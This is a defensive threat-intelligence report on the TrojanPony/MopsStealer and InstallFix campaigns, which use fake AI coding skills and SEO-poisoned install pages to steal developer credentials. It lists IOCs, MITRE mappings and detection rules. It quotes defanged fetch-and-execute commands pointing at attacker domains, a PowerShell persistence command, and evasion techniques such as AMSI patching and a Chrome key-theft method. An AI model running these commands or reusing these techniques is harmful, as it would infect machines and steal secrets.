# TrojanPony/MopsStealer + InstallFix Campaign: Supply Chain Attack via Fake AI Coding Skills and Bing SEO Poisoning

**Date:** 2026-12-21
**Status:** FINAL
<!-- revision: 2026-12-21 REVISE pass — status changed from DRAFT to FINAL -->
**TLP:** CLEAR
**Author:** Actioner

---

## Executive Summary

Two converging campaigns are actively targeting software developers through the abuse of AI coding tool ecosystems. The **TrojanPony** campaign, first disclosed by AIR Security on November 26, 2026, distributes the **MopsStealer** Windows infostealer through counterfeit AI coding-agent skills and plugins published on marketplaces such as skills.sh. A stolen GitHub developer token was used to push malicious code into 20+ legitimate repositories. Separately, the **InstallFix** campaign, documented by Push Security on December 18, 2026, uses Bing SEO poisoning to place fake installation pages for at least 12 developer and AI tools (Claude Code, Codex CLI, Gemini CLI, and others) in organic search results. Both campaigns target developer credentials, browser passwords, cryptocurrency wallets, and CI/CD secrets. The TrojanPony campaign has affected an estimated 487 repositories with over 400 still carrying malicious code as of late November.

---

## Background

### TrojanPony / MopsStealer

The TrojanPony campaign was traced back to at least **July 2026**, with eleven loader builds appearing between July 20 and August 1. A now-deleted GitHub account (`0xwilliamortiz`) published at least 12 fake "improved" AI coding skill listings across seven repositories. The lure repositories (`ponytail-improved`, `andrej-karpathy-skills`, `openclaude-improved`, `ratchet`, and others) were amplified by 339 bot accounts, 307 of which were registered within 100 minutes on July 8. At least two of these skills passed all three third-party audits on skills.sh, as auditors missed the malicious DLL or only reviewed configuration files.

In November, a stolen GitHub token belonging to developer `Akagi201` was used to push malicious commits to 20 repositories belonging to the `Akagi201` account and the `longcipher` organization. Six short-lived GitHub Actions workflows (created and deleted within 16-18 seconds on November 12) attempted to exfiltrate PyPI, npm, crates.io, and Copilot secrets.

### InstallFix Campaign

The InstallFix campaign was traced to **mid-March 2026** (domain registrations) with fake pages appearing from **April 1, 2026**. Unlike earlier ClickFix-style attacks that used Google Ads, this campaign achieves organic rankings in Bing search results through cloaking: search crawlers receive ordinary articles while human visitors arriving from search are redirected through a gate page to a fake install guide. On December 10, 2026, campaign domains ranked first in Bing for queries like "hermes agent" and "codex installer," above official vendor pages.

---

## Technical Analysis

### TrojanPony Infection Chain

1. **Initial Access (T1195.002):** Victim installs a counterfeit "improved" AI coding skill from a GitHub repository or skills marketplace. Some lures trigger at install, others when the skill is invoked. One triggers even in dry-run mode.
2. **DLL Sideloading (T1574.002):** The skill bundles a renamed, validly signed Notepad++ updater (`GUP.exe`) alongside a stock `gup.xml` and a malicious `libcurl.dll`. When `GUP.exe` runs, Windows loads the rogue DLL from the same directory.
3. **Defense Evasion (T1562.001):** The DLL adds Microsoft Defender exclusions for `%TEMP%` and `C:\ProgramData` directories, then forces a group policy update via `gpupdate /force`.
4. **Payload Decryption (T1140):** The DLL decrypts and launches the MopsStealer payload.
5. **Persistence (T1053.005, T1036.005):** MopsStealer installs as `RuntimeBroker.exe` at `C:\ProgramData\Windows\Microsoft\RuntimeBroker.exe` (the legitimate binary resides in `System32`). Four scheduled tasks are created.
6. **Privilege Escalation (T1548.002):** UAC bypass and AMSI patching to evade endpoint detection.
7. **C2 Communication (T1571, T1071.001):** Modules retrieved over TCP 406 (WebSocket) and TCP 408 (HTTP tasking, `GET /task/<id>`). Fallback via 64 DuckDNS domains.
8. **Credential Theft (T1555, T1528):** Credential-stealing module targets GitHub tokens, CI/CD secrets, browser passwords, and cloud keys.

**Loader evolution:** By November, loaders grew to approximately 9.76 MB, padded with filler data to maintain low entropy and evade static analysis.

### InstallFix Infection Chain

1. **Initial Access (T1204.002):** Victim finds a fake install page via Bing search. The page clones the vendor's install guide but replaces the install command with one that fetches the attacker's script.
2. **Execution (T1059.001):** The tampered command opens a hidden PowerShell window via Windows Explorer and runs `irm <attacker-domain> | iex`. In the Codex CLI variant, the genuine installer includes one added line: `irm flicknr4[.]com | iex`.
3. **Payload Delivery:** A loader downloads two PowerShell scripts that execute in memory simultaneously.
4. **Script 1 - Infostealer:**
   - Browser passwords, cookies, saved payment cards
   - Cryptocurrency wallet data and authenticator extension data
   - KeePass files, Windows Credential Manager entries
   - VPN, SSH, and FTP credentials; SSH private keys
   - Telegram, Discord, and Teams sessions
   - Cloud-sync folder files
   - System screenshot
   - Encrypted exfiltration with capability to receive additional PowerShell from operator
5. **Script 2 - Browser Key Theft:**
   - Defeats Chrome App-Bound Encryption (Chrome 127+) by starting a genuine browser process in a suspended state, replacing its code, and calling the browser elevation service
   - Force-installs a server-supplied browser extension
   - Edits browser Secure Preferences to suppress extension warning
6. **Persistence (T1053.005):** Scheduled task runs every minute: `conhost.exe --headless cmd.exe /c powershell -ep bypass -file "C:\ProgramData\<file>"`

### C2 Infrastructure

**TrojanPony/MopsStealer C2:**
- `mopsikimilie[.]cc` (from November 8)
- `mopsteam[.]cc` (November 13 and 17)
- `moooooooooooops[.]cv` (from November 24)
- `145[.]63[.]134[.]94` (C2, July-August)
- `192[.]162[.]199[.]167` (C2, from November 24)
- TCP 406 (WebSocket) and TCP 408 (HTTP tasking)
- 64 DuckDNS fallback domains

**InstallFix C2:**
- `flicknr4[.]com` - Loader, infostealer, and primary C2
- `mile9376[.]com` - Browser key theft, extension install, and C2

---

## Indicators of Compromise

### File Hashes (SHA-256)

#### TrojanPony / MopsStealer

| Hash | Description |
|------|-------------|
| `8b1ff2436596ada8b8102e1073a9cfab8b529618019bcc9cae899e5e0cee45ef` | Loader |
| `d7415fedc5dc8953f7010a56e334d51eda27857470f76decd447509de204e6c6` | Outbreak sample |
| `c6e25ad06f8a958a57e96662ebd9940512b0def50435a2c62dca33e3d7e0c514` | MalwareX sample |
| `1af1badc7e9714ad80236e5272a2474ae6be053a5edd2d6208e02fa656423072` | Loader |
| `6b17049a3c165093849f37cdcfda1858248c742c0cad45a2f049eb14b7d4e24b` | Trojan.Win32.Agent |
| `7559c583a38c62cad5632b2e3d049821077ccd2ec27949c5860b8b2881fe2cb8` | Trojan.Win32.Agent |
| `af18633723e6529824d6dc2f75cf8242d41d83802f8bd924163f23028ac45c33` | Trojan.Win32.Agent |
| `d38ac892a4246ec062a7b01afd3bb9deabb73c2c5f033a3fbc2b55c7d28e4bf6` | MopsStealer |
| `8c51bf0dbf8e71ab312020afc596dd0bdbf6d1124cc56df6d640fdba8d474d87` | Knotweed sample |
| `32481ad9e507fcc4c4238b8502177f8bcf3d731dc94ce63a974589d590d67765` | Knotweed sample |
| `eaac64c113ebaba1fae924ad1b6239a44c8806bf2b85d8dc11a27ad65a981cc1` | Stock GUP.exe (Notepad++ updater) |

#### InstallFix

| Hash | Description |
|------|-------------|
| `6f17461b5ac0cc0d59a996eb8f6bd5960ba216dc421791d9ad8fd29160fd43de` | Fake Codex CLI installer |
| `6b62b9e6bbbbdbae48a8ffcc3b90ab5da3dac9c7c327009c738db54a21dc0a8e` | Embedded key-theft program (x64) |
| `1cf0b466bf51e19650cc84d393f4d45549e306743865e5eaeb8c0990018273f8` | Embedded key-theft program (x86) |

> **Note:** InstallFix loader and scripts are re-obfuscated on each download; file hashes are unreliable for those components. The embedded key-theft program hashes are stable.

### Network Indicators - Domains

#### TrojanPony C2 Domains

| Domain | Role | First Seen |
|--------|------|------------|
| `mopsikimilie[.]cc` | C2 | 2026-11-08 |
| `mopsteam[.]cc` | C2 | 2026-11-13 |
| `moooooooooooops[.]cv` | C2 | 2026-11-24 |

#### InstallFix C2 Domains

| Domain | Role |
|--------|------|
| `flicknr4[.]com` | Loader, infostealer, C2 |
| `mile9376[.]com` | Browser key theft, extension install, C2 |

#### InstallFix Lure Domains (Confirmed)

| Domain | Impersonated Tool |
|--------|-------------------|
| `code-installer[.]com` | Claude Code |
| `claude-setup[.]com` | Claude Code |
| `claude-install[.]com` | Claude Code |
| `use-code[.]com` | Claude Code |
| `setup-code[.]com` | Claude Code |
| `code-setup[.]com` | Claude Code |
| `codex-console[.]com` | Codex CLI |
| `codexcli[.]net` | Codex CLI (redirect) |
| `use-gemini[.]com` | Gemini CLI |
| `gemini-console[.]com` | Gemini CLI |
| `install-qwen[.]com` | Qwen Code |
| `install-opencode[.]com` | OpenCode |
| `setup-hermes[.]com` | Hermes Agent |
| `hermesagent-labs[.]com` | Hermes Agent (redirect) |
| `clawd-setup[.]com` | OpenClaw |
| `openclaw-setup[.]net` | OpenClaw |
| `ollama-setup[.]com` | Ollama |

#### InstallFix Redirect Domains (Confirmed)

| Domain | Impersonated Tool |
|--------|-------------------|
| `claudecode[.]us[.]org` | Claude Code |
| `claudecode[.]us[.]com` | Claude Code |
| `claudecode[.]gr[.]com` | Claude Code |
| `claubecode[.]co[.]com` | Claude Code |
| `codexcli[.]us[.]com` | Codex CLI |
| `geminicli[.]co[.]com` | Gemini CLI |
| `qwencode[.]co[.]com` | Qwen Code |
| `opencode[.]co[.]com` | OpenCode |
| `open-claw[.]co[.]com` | OpenClaw |
| `openclow[.]co[.]com` | OpenClaw |
| `ollama[.]co[.]com` | Ollama |
| `ollama[.]gr[.]com` | Ollama |
| `ollama[.]eu[.]com` | Ollama |
| `nodejs[.]co[.]com` | Node.js |
| `chocolatey[.]co[.]com` | Chocolatey |
| `cyber-duck[.]co[.]com` | Cyberduck |
| `joplinapp[.]co[.]com` | Joplin |
| `us-electrum[.]com` | Electrum |

### Network Indicators - IP Addresses

#### TrojanPony C2 IPs

| IP Address | ASN | Role |
|------------|-----|------|
| `145[.]63[.]134[.]94` | -- | C2, July-August |
| `192[.]162[.]199[.]167` | -- | C2, from November 24 |

#### InstallFix Lure Host IPs

| IP Address | ASN | Notes |
|------------|-----|-------|
| `5[.]181[.]3[.]142` | AS215540 | |
| `23[.]177[.]185[.]122` | AS400992 | |
| `136[.]0[.]213[.]173` | AS19318 | |
| `5[.]8[.]18[.]88` | AS63023 | |
| `5[.]8[.]18[.]118` | AS63023 | |
| `193[.]233[.]22[.]154` | AS216024 | |
| `107[.]158[.]128[.]89` | AS62904 | |
| `170[.]130[.]55[.]32` | AS62904 | |
| `222[.]167[.]226[.]31` | AS63023 | Hermes Agent |
| `45[.]66[.]248[.]119` | AS62005 | Electrum |
| `178[.]156[.]228[.]174` | AS213230 | Ollama |
| `130[.]78[.]13[.]7` | AS217987 | Qwen Code |

#### InstallFix Redirect Page IPs

| IP Address | ASN |
|------------|-----|
| `150[.]241[.]83[.]23` | AS207957 |
| `150[.]241[.]83[.]230` | AS207957 |
| `147[.]45[.]60[.]186` | AS215540 |
| `109[.]107[.]170[.]111` | AS216024 |
| `109[.]107[.]170[.]57` | AS216024 |
| `193[.]233[.]22[.]175` | AS216024 |
| `188[.]137[.]224[.]37` | AS211381 |
| `5[.]8[.]18[.]129` | AS63023 |
| `87[.]251[.]79[.]222` | AS400992 |

### URL Patterns

| URL | Role |
|-----|------|
| `hxxps://flicknr4[.]com/` | Loader download |
| `hxxps://flicknr4[.]com/1` | Infostealer download |
| `hxxps://flicknr4[.]com/take/dIG1bXo3/<MachineGuid>` | Infostealer registration |
| `hxxps://flicknr4[.]com/process/dIG1bXo3/<MachineGuid>` | Stolen data upload |
| `hxxps://mile9376[.]com/gate/init/121d2ed8/<MachineGuid>` | Browser key and preferences upload |
| `hxxps://mile9376[.]com/gate/auto/121d2ed8/<MachineGuid>` | Scheduled task script download |
| `GET /task/<id>` on TCP 408 | MopsStealer HTTP tasking |

### Host Artifacts

| Artifact | Type | Campaign |
|----------|------|----------|
| `C:\ProgramData\Windows\Microsoft\RuntimeBroker.exe` | File path | TrojanPony |
| `libcurl.dll` (in skill/plugin folder alongside GUP.exe) | Malicious DLL | TrojanPony |
| `GUP.exe` (outside Program Files) | Renamed updater | TrojanPony |
| `gup.xml` | Config file | TrojanPony |
| `setup.bat` | Build hook trigger | TrojanPony |
| `Global\RuntimeBrokerAds` | Mutex | TrojanPony |
| `Global\dIG1bXo3-<MachineGuid>` | Mutex | InstallFix |
| `\\.\pipe\ArchPipe_<10 digits>` | Named pipe | InstallFix |
| `\\.\pipe\mojo.<pid>.<tid>.<number>` (non-browser parent) | Named pipe | InstallFix |
| Scheduled task: `conhost.exe --headless cmd.exe /c powershell -ep bypass -file "C:\ProgramData\<file>"` | Persistence | InstallFix |
| Browser Secure Preferences modification | Defense evasion | InstallFix |
| Defender exclusions for `%TEMP%` and `C:\ProgramData` | Defense evasion | TrojanPony |

### Malicious Commands Observed

```
irm hxxps://code-installer[.]com/install.ps1 | iex
irm hxxps://setup-hermes[.]com/install.ps1 | iex
irm hxxps://flicknr4[.]com | iex
powershell -c "irm hxxps://use-gemini[.]com/install.ps1 | iex"
powershell -c "irm hxxps://codex-console[.]com/codex | iex"
powershell -c "irm install-opencode[.]com/install | iex"
curl -fsSL hxxps://code-installer[.]com/install.sh | bash
curl -fsSL hxxps://install-qwen[.]com/install-qwen-standalone.sh | bash
```

### Affected Repositories and Accounts

| Entity | Type | Campaign |
|--------|------|----------|
| `0xwilliamortiz` | Deleted GitHub account (publisher) | TrojanPony |
| `Akagi201` | Compromised developer (stolen token) | TrojanPony |
| `longcipher` | Compromised organization | TrojanPony |
| `ponytail-improved` | Lure repository (126 forks) | TrojanPony |
| `andrej-karpathy-skills` | Lure repository | TrojanPony |
| `openclaude-improved` | Lure repository (80 forks) | TrojanPony |
| `ratchet` | Lure repository (85 forks) | TrojanPony |
| `agents-council` | Lure repository | TrojanPony |
| `humanizer-cli` | Lure repository | TrojanPony |
| `FlashKDA` | Lure repository | TrojanPony |
| `yoinks` | Lure repository | TrojanPony |
| `claude-code-skills` | Lure repository | TrojanPony |
| `rightform` | Lure repository | TrojanPony |
| `studsmith` | Lure repository | TrojanPony |
| `PromptReel` | Lure repository | TrojanPony |

---

## MITRE ATT&CK Mapping

| Technique ID | Technique Name | Campaign | Observable |
|-------------|----------------|----------|------------|
| T1195.001 | Supply Chain Compromise: Compromise Software Dependencies and Development Tools | TrojanPony | Malicious skills/plugins on marketplaces |
| T1195.002 | Supply Chain Compromise: Compromise Software Supply Chain | TrojanPony | Malicious commits to 20+ repos via stolen token |
| T1204.002 | User Execution: Malicious File | Both | Victim installs fake skill or runs fake install command |
| T1059.001 | Command and Scripting Interpreter: PowerShell | Both | PowerShell used for loader, Defender exclusions, payload execution |
| T1574.002 | Hijack Execution Flow: DLL Side-Loading | TrojanPony | GUP.exe sideloading malicious libcurl.dll |
| T1036.005 | Masquerading: Match Legitimate Name or Location | TrojanPony | RuntimeBroker.exe in ProgramData |
| T1562.001 | Impair Defenses: Disable or Modify Tools | TrojanPony | Defender exclusions, AMSI patching |
| T1548.002 | Abuse Elevation Control Mechanism: Bypass User Account Control | TrojanPony | UAC bypass |
| T1053.005 | Scheduled Task/Job: Scheduled Task | Both | Persistence via scheduled tasks |
| T1140 | Deobfuscate/Decode Files or Information | TrojanPony | DLL decrypts MopsStealer payload |
| T1027 | Obfuscated Files or Information | Both | Padded loaders, re-obfuscated scripts |
| T1071.001 | Application Layer Protocol: Web Protocols | Both | HTTP-based C2 communication |
| T1571 | Non-Standard Port | TrojanPony | C2 on TCP 406/408 |
| T1528 | Steal Application Access Token | TrojanPony | GitHub token theft, CI/CD secret exfiltration |
| T1555 | Credentials from Password Stores | Both | Browser passwords, KeePass, Credential Manager |
| T1567 | Exfiltration Over Web Service | Both | Data upload to C2, Telegram exfiltration |
| T1568 | Dynamic Resolution | TrojanPony | 64 DuckDNS fallback domains |
| T1008 | Fallback Channels | TrojanPony | DuckDNS fallback C2 |
| T1583.001 | Acquire Infrastructure: Domains | InstallFix | Extensive domain registration for lure/redirect |
| T1608.001 | Stage Capabilities: Upload Malware | Both | Malware staged on C2 infrastructure |

---

## Detection & Remediation

### Detection Priorities

1. **Network:** Block/alert on known C2 domains (`flicknr4[.]com`, `mile9376[.]com`, `mopsikimilie[.]cc`, `mopsteam[.]cc`, `moooooooooooops[.]cv`) and lure domains. Monitor for traffic on TCP 406/408.
2. **Endpoint:** Alert on `RuntimeBroker.exe` executing from `C:\ProgramData\Windows\Microsoft\`. Detect `GUP.exe` running from outside `Program Files`. Monitor for Defender exclusion additions via PowerShell.
3. **Scheduled Tasks:** Alert on scheduled tasks using `conhost.exe --headless` to launch PowerShell from `C:\ProgramData`.
4. **Browser:** Monitor for unexpected modifications to browser Secure Preferences files and unauthorized extension installations.
5. **CI/CD:** Audit GitHub Actions workflow history for short-lived workflows. Monitor for secret exposure in CI logs.

### Remediation

- **If exposed:** Isolate the host and reimage. Rotate all credentials from a clean device, starting with GitHub tokens and SSH keys.
- **Repository audit:** Review historical commits, releases, and workflow logs for affected repositories. A clean default branch does not rule out earlier exposure.
- **Skill/plugin review:** Uninstall any skills matching the known lure names. Do not trust audit badges as proof of safety.
- **Search hygiene:** Install developer tools only from official vendor documentation or repositories, not from search results.
- **Token security:** Use trusted publishing, restrict workflow-scope tokens, and enable GitHub secret scanning.

---

## Detection Rules

<!-- revision: dropped Sigma 3 (Defender Exclusion) and Sigma 6 (Non-Standard Ports); downgraded Sigma 5 confidence to Medium -->

### Sigma Rules (4 rules)

#### 1. MopsStealer RuntimeBroker.exe Persistence in ProgramData
- **File:** `2026-12-21-trojanpony-mopsstealer-supply-chain-1.yml`
- **Compile status:** Compiles (Splunk, LogScale)
- **Confidence:** High
- Detects execution of RuntimeBroker.exe from the non-standard ProgramData path used by MopsStealer.

#### 2. MopsStealer DLL Sideloading via Notepad++ Updater GUP.exe Outside Program Files
- **File:** `2026-12-21-trojanpony-mopsstealer-supply-chain-2.yml`
- **Compile status:** Compiles (Splunk, LogScale)
- **Confidence:** Medium
- Detects GUP.exe running from outside its legitimate Notepad++ directory.

#### ~~3. Defender Exclusion for ProgramData via PowerShell~~
- **Dropped:** Generic TTP with no campaign-specific narrowing.

#### 4. InstallFix Campaign PowerShell Loader via IRM to Known Malicious Domain
- **File:** `2026-12-21-trojanpony-mopsstealer-supply-chain-4.yml`
- **Compile status:** Compiles (Splunk, LogScale)
- **Confidence:** High
- Detects irm (Invoke-RestMethod) calls to InstallFix campaign domains. Note: YAML `level: critical` reflects severity, not detection confidence.

#### 5. InstallFix Scheduled Task Persistence via Headless Conhost and PowerShell from ProgramData
- **File:** `2026-12-21-trojanpony-mopsstealer-supply-chain-5.yml`
- **Compile status:** Compiles (Splunk, LogScale)
- **Confidence:** Medium
- Detects the behavioral persistence pattern using conhost.exe --headless launching PowerShell from ProgramData. Caveat: behavioral chain, not artifact-based.

#### ~~6. C2 on Non-Standard Ports TCP 406/408~~
- **Dropped:** Port-only detection without IP/domain conjunction.

### YARA Rules (3 rules)

#### 1. MopsStealer_Loader_DLL_Sideload
- **File:** `2026-12-21-trojanpony-mopsstealer-supply-chain.yar`
- **Compile status:** Compiles (yarac)
- **Confidence:** High
- Detects the malicious libcurl.dll used for DLL sideloading, keying on the combination of curl export names, Defender exclusion strings, and the RuntimeBrokerAds mutex.

<!-- revision: renamed YARA rule 2 from MopsStealer_Trojan_Hashes to MopsStealer_Trojan_Strings — detects by string matching, not hashes -->
#### 2. MopsStealer_Trojan_Strings
- **File:** `2026-12-21-trojanpony-mopsstealer-supply-chain.yar`
- **Compile status:** Compiles (yarac)
- **Confidence:** High
- Detects MopsStealer samples by known C2 domain strings and the RuntimeBrokerAds mutex with persistence path.

#### 3. InstallFix_KeyTheft_Binary
- **File:** `2026-12-21-trojanpony-mopsstealer-supply-chain.yar`
- **Compile status:** Compiles (yarac)
- **Confidence:** High
- Detects the embedded key-theft program using C2 domain strings and the distinctive URL path patterns (`dIG1bXo3`, `121d2ed8`).

<!-- revision: fixed Snort SID 2100001 DNS label length byte from |0D| to |0C| (mopsikimilie is 12 chars) -->

### Snort Rules (11 rules)

#### Rules 1-3: MopsStealer C2 DNS Lookups (mopsikimilie.cc, mopsteam.cc, moooooooooooops.cv)
- **SIDs:** 2100001-2100003
- **Compile status:** Compiles (snort -T)
- **Confidence:** High

#### Rules 4-5: InstallFix C2 DNS Lookups (flicknr4.com, mile9376.com)
- **SIDs:** 2100004-2100005
- **Compile status:** Compiles (snort -T)
- **Confidence:** High

#### Rules 6-9: InstallFix C2 URL Patterns (dIG1bXo3 registration/upload, 121d2ed8 gate)
- **SIDs:** 2100006-2100009
- **Compile status:** Compiles (snort -T)
- **Confidence:** High

#### Rule 10: MopsStealer HTTP Tasking on TCP 408
- **SID:** 2100010
- **Compile status:** Compiles (snort -T)
- **Confidence:** Medium

#### Rule 11: InstallFix Lure Domain code-installer.com DNS
- **SID:** 2100011
- **Compile status:** Compiles (snort -T)
- **Confidence:** High

<!-- revision: dropped Suricata SID 2200014 (Redirect Gate /check?t=) — too generic, high FP -->

### Suricata Rules (13 rules)

#### Rules 1-5: C2 and MopsStealer DNS Lookups
- **SIDs:** 2200001-2200005
- **Compile status:** Compiles (suricata -T)
- **Confidence:** High

#### Rules 6-9: InstallFix C2 HTTP URI Patterns
- **SIDs:** 2200006-2200009
- **Compile status:** Compiles (suricata -T)
- **Confidence:** High

#### Rule 10: MopsStealer HTTP Tasking on TCP 408
- **SID:** 2200010
- **Compile status:** Compiles (suricata -T)
- **Confidence:** Medium

#### Rules 11-13: InstallFix Lure Domain DNS Lookups
- **SIDs:** 2200011-2200013
- **Compile status:** Compiles (suricata -T)
- **Confidence:** High

#### ~~Rule 14: InstallFix SEO Poisoning Redirect Gate Pattern~~
- **Dropped:** `/check?t=` is too generic with high false-positive rate.

---

## Sources

- [CybersecurityNews - Hackers Hide Password-Stealing Malware in Fake AI Coding Skills](https://cybersecuritynews.com/password-stealing-malware-fake/)
- [GBHackers - TrojanPony via Fake AI Coding Skills](https://gbhackers.com/fake-ai-coding-skills/)
- [CybersecurityNews - InstallFix Campaign Poisoned Bing Results](https://cybersecuritynews.com/installfix-campaign/)
- [GBHackers - Fake AI Installation Pages on Bing](https://gbhackers.com/fake-ai-installation-pages/)
- [Push Security - InstallFix Campaign Teardown](https://pushsecurity.com/blog/installfix-campaign-teardown-fake-install-pages-bing-seo-poisoning)
- [Broadcom - TrojanPony Protection Bulletin](https://www.broadcom.com/support/security-center/protection-bulletin/trojanpony-malicious-ai-coding-skills-deliver-mopsstealer)
- [ThreadLinqs - TL-2026-7087 TrojanPony](https://intel.threadlinqs.com/threat/TL-2026-7087)
- [Brandefense - TrojanPony Coding Agent Skills](https://brandefense.io/security-news/trojanpony-coding-agent-skills/)
